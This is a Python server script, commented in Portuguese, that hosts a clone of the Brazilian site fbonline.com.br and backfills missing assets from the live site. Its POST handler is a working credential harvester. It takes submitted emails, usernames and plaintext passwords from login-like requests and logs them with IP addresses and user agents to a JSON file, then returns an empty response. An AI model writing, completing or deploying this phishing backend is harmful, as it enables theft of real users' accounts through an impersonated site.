#!/usr/bin/env python3
import http.server, socketserver, os, re, hashlib, urllib.parse, urllib.request, mimetypes, sys, json
from datetime import datetime

PORT = int(os.environ.get("PORT", "10000"))
ROOT = os.path.dirname(os.path.abspath(__file__))
LIVE = "https://www.fbonline.com.br"
CACHE_DIR = os.path.join(ROOT, "_img_cache")

UA = "Mozilla/5.0 (X11; Linux aarch64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36"
IMG_ACCEPT = "image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8"

# Configuração do Log de Login
ENABLE_LOGIN_CAPTURE = True  # Mude para False para desligar o log
LOGIN_LOG_FILE = os.path.join(ROOT, "login_captures.json")

mimetypes.add_type("application/wasm", ".wasm")
mimetypes.add_type("text/css", ".css")
mimetypes.add_type("application/javascript", ".js")
mimetypes.add_type("application/json", ".json")
mimetypes.add_type("image/webp", ".webp")
mimetypes.add_type("image/svg+xml", ".svg")
mimetypes.add_type("font/woff2", ".woff2")
mimetypes.add_type("font/woff", ".woff")

IMAGE_EXTS = {".png", ".jpg", ".jpeg", ".webp", ".svg", ".gif", ".avif", ".ico"}

def dec_html(s):
    return s.replace("&amp;", "&").replace("&#38;", "&")

def fetch_remote(url, is_image=False):
    headers = {
        "User-Agent": UA,
        "Accept": IMG_ACCEPT if is_image else "*/*",
        "Referer": LIVE + "/",
        "Accept-Language": "pt-BR,pt;q=0.9,en;q=0.8",
    }
    req = urllib.request.Request(url, headers=headers)
    with urllib.request.urlopen(req, timeout=30) as r:
        ctype = r.headers.get("Content-Type")
        return r.read(), ctype

def find_local_by_name(name):
    if not name:
        return None
    candidates = [
        os.path.join(ROOT, name),
        os.path.join(ROOT, "images", name),
        os.path.join(CACHE_DIR, name),
    ]
    for c in candidates:
        if os.path.isfile(c):
            return c
    return None

def find_local_by_url_param(url_param):
    if not url_param:
        return None
    if url_param.startswith("http"):
        name = os.path.basename(urllib.parse.urlparse(url_param).path)
        return find_local_by_name(name)
    rel = url_param.lstrip("/")
    candidates = [
        os.path.join(ROOT, rel),
        os.path.join(ROOT, "public", rel),
        os.path.join(ROOT, "images", rel),
        os.path.join(ROOT, "_nuxt", rel),
    ]
    for c in candidates:
        if os.path.isfile(c):
            return c
    return find_local_by_name(os.path.basename(rel))

def save_cache(url_key, data, ext=".webp"):
    os.makedirs(CACHE_DIR, exist_ok=True)
    h = hashlib.sha1(url_key.encode()).hexdigest()[:16]
    path = os.path.join(CACHE_DIR, f"{h}{ext}")
    if not os.path.exists(path):
        with open(path, "wb") as f:
            f.write(data)
    return path

def guess_ext_from_url(url_param, ctype=None):
    if url_param:
        raw = url_param
        if raw.startswith("http"):
            raw = urllib.parse.urlparse(raw).path
        elif "%2F" in raw or "%3A" in raw:
            raw = urllib.parse.unquote(raw)
        _, ext = os.path.splitext(raw)
        if ext and len(ext) <= 5:
            return ext.lower()
    if ctype:
        if "webp" in ctype: return ".webp"
        if "png" in ctype: return ".png"
        if "jpeg" in ctype or "jpg" in ctype: return ".jpg"
        if "svg" in ctype: return ".svg"
    return ".webp"

def search_original_url_in_files(filename):
    """Procura a URL completa (ActiveStorage, etc.) que contém o nome do arquivo dentro dos arquivos do clone."""
    if not filename:
        return None
    pat = re.compile(r'https?(?::|%3A)(?:\\?/|%2F){2}[^"\'\s<>`]+' + re.escape(filename), re.I)
    for dp, dns, fns in os.walk(ROOT):
        dns[:] = [d for d in dns if d not in ("_img_cache", "fonts")]
        for fn in fns:
            if os.path.splitext(fn)[1].lower() not in {".html", ".js", ".json", ".css", ".md", ".txt"}:
                continue
            p = os.path.join(dp, fn)
            try:
                with open(p, "r", encoding="utf-8", errors="ignore") as f:
                    txt = f.read()
            except Exception:
                continue
            if filename not in txt:
                continue
            for m in pat.finditer(txt):
                u = m.group(0)
                u = u.replace("\\/", "/").replace("&amp;", "&")
                if "%3A" in u or "%2F" in u:
                    u = urllib.parse.unquote(u)
                if u.startswith("http"):
                    return u
    return None

def append_login_log(entry):
    """Salva a entrada de login no arquivo JSON de forma atômica."""
    if not ENABLE_LOGIN_CAPTURE:
        return
    
    logs = []
    if os.path.exists(LOGIN_LOG_FILE):
        try:
            with open(LOGIN_LOG_FILE, 'r', encoding='utf-8') as f:
                logs = json.load(f)
        except (json.JSONDecodeError, IOError):
            logs = []
    
    logs.append(entry)
    
    # Escrita atômica
    tmp_file = f"{LOGIN_LOG_FILE}.tmp"
    try:
        with open(tmp_file, 'w', encoding='utf-8') as f:
            json.dump(logs, f, indent=2, ensure_ascii=False)
        os.replace(tmp_file, LOGIN_LOG_FILE)
    except Exception as e:
        print(f"[ERROR] Falha ao salvar log de login: {e}")

class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=ROOT, **kwargs)

    def do_POST(self):
        # --- 1. LEITURA ROBUSTA DO BODY ---
        body = b''
        content_length = int(self.headers.get('Content-Length', 0) or 0)
        
        if content_length > 0:
            body = self.rfile.read(content_length)
        elif self.headers.get('Transfer-Encoding', '').lower() == 'chunked':
            # Leitura simplificada para chunked (raro em POSTs de login, mas possível)
            while True:
                size_str = self.rfile.readline().strip()
                try:
                    size = int(size_str, 16)
                except ValueError:
                    break
                if size == 0:
                    self.rfile.readline() # CRLF final
                    break
                body += self.rfile.read(size)
                self.rfile.readline() # CRLF após chunk
        
        # --- 2. PARSING DOS DADOS ---
        data = {}
        content_type = self.headers.get('Content-Type', '')
        
        if 'application/json' in content_type:
            try:
                data = json.loads(body.decode('utf-8'))
            except (json.JSONDecodeError, UnicodeDecodeError):
                pass
        elif 'application/x-www-form-urlencoded' in content_type:
            try:
                parsed = urllib.parse.parse_qs(body.decode('utf-8'))
                data = {k: v[0] for k, v in parsed.items()}
            except Exception:
                pass
        else:
            # Fallback genérico: tenta JSON primeiro, depois URL-encoded
            try:
                data = json.loads(body.decode('utf-8'))
            except Exception:
                try:
                    parsed = urllib.parse.parse_qs(body.decode('utf-8'))
                    data = {k: v[0] for k, v in parsed.items()}
                except Exception:
                    data = {"raw_body": body.decode('utf-8', errors='ignore')}

        # --- 3. DIAGNÓSTICO E CAPTURA ---
        path_lower = self.path.lower()
        
        # Palavras-chave amplas para rotas de auth
        auth_keywords = ['login', 'auth', 'session', 'signin', 'account', 'user', 'api']
        is_auth_route = any(k in path_lower for k in auth_keywords)
        
        # Chaves comuns de credenciais
        cred_keys = ['email', 'username', 'password', 'pass', 'user', 'login', 'identity']
        has_credentials = any(k in data for k in cred_keys)
        
        # Se for rota de auth, capturamos. 
        # Se não for rota de auth, mas tiver credenciais, também capturamos (debug).
        should_capture = is_auth_route or has_credentials
        
        if should_capture:
            # Tenta extrair email e password das chaves prováveis
            email_val = next((data.get(k) for k in ['email', 'username', 'user', 'identity'] if k in data), 'unknown')
            pass_val = next((data.get(k) for k in ['password', 'pass'] if k in data), 'empty')
            
            entry = {
                "timestamp": datetime.now().isoformat(),
                "path": self.path,
                "method": self.command,
                "email": email_val,
                "password": pass_val,
                "ip": self.client_address[0],
                "user_agent": self.headers.get('User-Agent', 'unknown'),
                "content_type": content_type,
                "is_likely_login": is_auth_route and has_credentials,
                "all_data": data
            }
            
            append_login_log(entry)
            print(f"[CAPTURED] POST {self.path} | Email: {email_val} | Pass: {'*' * len(pass_val) if pass_val != 'empty' else 'N/A'}")
        
        # --- 4. RESPOSTA ---
        self.send_response(204)
        self.send_header("Cache-Control", "no-store")
        self.end_headers()

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(parsed.query)
        path = parsed.path

        # 1) Rotas de otimização de imagem: /image?url=... ou /_ipx/...
        if "url" in qs and ("image" in path or "_ipx" in path):
            url_param = dec_html(qs["url"][0])
            local = find_local_by_url_param(url_param)
            if local:
                return self.serve_file(local)

            candidates = []
            # Tenta baixar diretamente a URL original (inclusive app.fbonline.com.br ActiveStorage)
            if url_param.startswith("http"):
                candidates.append(url_param)
            else:
                candidates.append(LIVE + (url_param if url_param.startswith("/") else "/" + url_param))
            # Tenta pelo próprio endpoint IPX do site original
            candidates.append(LIVE + path + ("?" + parsed.query if parsed.query else ""))

            for cand in candidates:
                try:
                    data, ctype = fetch_remote(cand, is_image=True)
                    ext = guess_ext_from_url(url_param, ctype)
                    save_cache(url_param, data, ext)
                    return self.send_bytes(data, ctype or mimetypes.guess_type("x" + ext)[0] or "image/webp")
                except Exception:
                    continue

            # Se falhou, tenta achar o arquivo pelo nome no clone
            base = os.path.basename(urllib.parse.urlparse(url_param).path) if url_param.startswith("http") else os.path.basename(url_param)
            local = find_local_by_name(base)
            if local:
                return self.serve_file(local)
            return self.send_error(404, "Image not found")

        # 2) Arquivo local existe?
        local = self.translate_path(path)
        if os.path.isfile(local):
            return self.serve_file(local)

        # 3) Arquivo direto faltante (ex.: /247b1f6e4cb8afb3.PNG, /_nuxt/..., /images/...)
        ext = os.path.splitext(path)[1].lower()
        base = os.path.basename(path)
        if ext in IMAGE_EXTS:
            # tenta achar pelo nome nas pastas locais
            local = find_local_by_name(base)
            if local:
                return self.serve_file(local)

            # tenta baixar de www.fbonline.com.br/<filename>
            for cand in [LIVE + path]:
                try:
                    data, ctype = fetch_remote(cand, is_image=True)
                    self.save_local_file(path, data)
                    return self.send_bytes(data, ctype or mimetypes.guess_type(path)[0] or "application/octet-stream")
                except Exception:
                    pass

            # tenta achar a URL original (ActiveStorage app.fbonline.com.br) dentro dos arquivos do clone
            orig_url = search_original_url_in_files(base)
            if orig_url:
                try:
                    data, ctype = fetch_remote(orig_url, is_image=True)
                    self.save_local_file(path, data)
                    save_cache(base, data, guess_ext_from_url(orig_url, ctype))
                    return self.send_bytes(data, ctype or mimetypes.guess_type(path)[0] or "application/octet-stream")
                except Exception:
                    pass

            return self.send_error(404, "Image not found")

        # 4) Fallback para assets estáticos faltantes (/_nuxt/*.wasm, *.css, *.js, *.json, etc.)
        if not path.startswith("/api/") and path != "/":
            # tenta baixar do site original e salvar localmente
            if path.startswith("/_nuxt/") or path.startswith("/assets/") or ext in {".wasm", ".css", ".js", ".json", ".woff2", ".woff", ".svg"}:
                try:
                    data, ctype = fetch_remote(LIVE + path, is_image=False)
                    self.save_local_file(path, data)
                    if ext == ".wasm":
                        ctype = "application/wasm"
                    return self.send_bytes(data, ctype or mimetypes.guess_type(path)[0] or "application/octet-stream")
                except Exception:
                    pass

        # 5) Fallback SPA (rotas do Nuxt sem extensão -> index.html)
        if not ext and os.path.isfile(os.path.join(ROOT, "index.html")):
            return self.serve_file(os.path.join(ROOT, "index.html"))

        return super().do_GET()

    def save_local_file(self, url_path, data):
        rel = url_path.lstrip("/")
        dest = os.path.normpath(os.path.join(ROOT, rel))
        if not dest.startswith(ROOT):
            return
        os.makedirs(os.path.dirname(dest), exist_ok=True)
        if not os.path.exists(dest):
            with open(dest, "wb") as f:
                f.write(data)

    def serve_file(self, file_path):
        ctype, _ = mimetypes.guess_type(file_path)
        if file_path.endswith(".wasm"):
            ctype = "application/wasm"
        with open(file_path, "rb") as f:
            data = f.read()
        self.send_bytes(data, ctype or "application/octet-stream")

    def send_bytes(self, data, ctype):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, fmt, *args):
        print(f"[{self.address_string()}] {fmt % args}")

class ThreadingServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True

if __name__ == "__main__":
    if not os.path.isfile(os.path.join(ROOT, "index.html")):
        print("index.html não encontrado em", ROOT)
        sys.exit(1)
    with ThreadingServer(("", PORT), Handler) as httpd:
        print(f"Servidor rodando em http://localhost:{PORT}")
